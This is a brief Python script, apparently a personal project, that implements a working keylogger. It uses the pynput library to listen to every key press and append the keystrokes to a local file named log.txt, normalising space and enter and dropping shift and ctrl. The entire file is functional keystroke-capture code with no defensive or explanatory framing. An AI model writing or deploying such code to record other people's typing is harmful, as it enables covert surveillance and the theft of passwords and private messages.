# -------------------------------------------------------------------------------
# Name:        main
# Purpose:
#
# Author:      Shrey Uniyal
#
# Created:     07-08-2025
# Copyright:   (c) Shrey Uniyal 2025
# Licence:     <your licence>
# -------------------------------------------------------------------------------

from pynput.keyboard import Listener


def write_to_file(key):
    key_data = str(key)
    key_data = key_data.replace("'", "")

    if key_data == 'Key.space':
        key_data = ' '
    if key_data == 'Key.shift':
        key_data = ''
    if key_data == 'Key.shift_r':
        key_data = ''
    if key_data == 'Key.ctrl_l':
        key_data = ''
    if key_data == 'Key.enter':
        key_data = "\n"

    with open("log.txt", 'a') as f:
        f.write(key_data)


with Listener(on_press=write_to_file) as listener:
    listener.join()
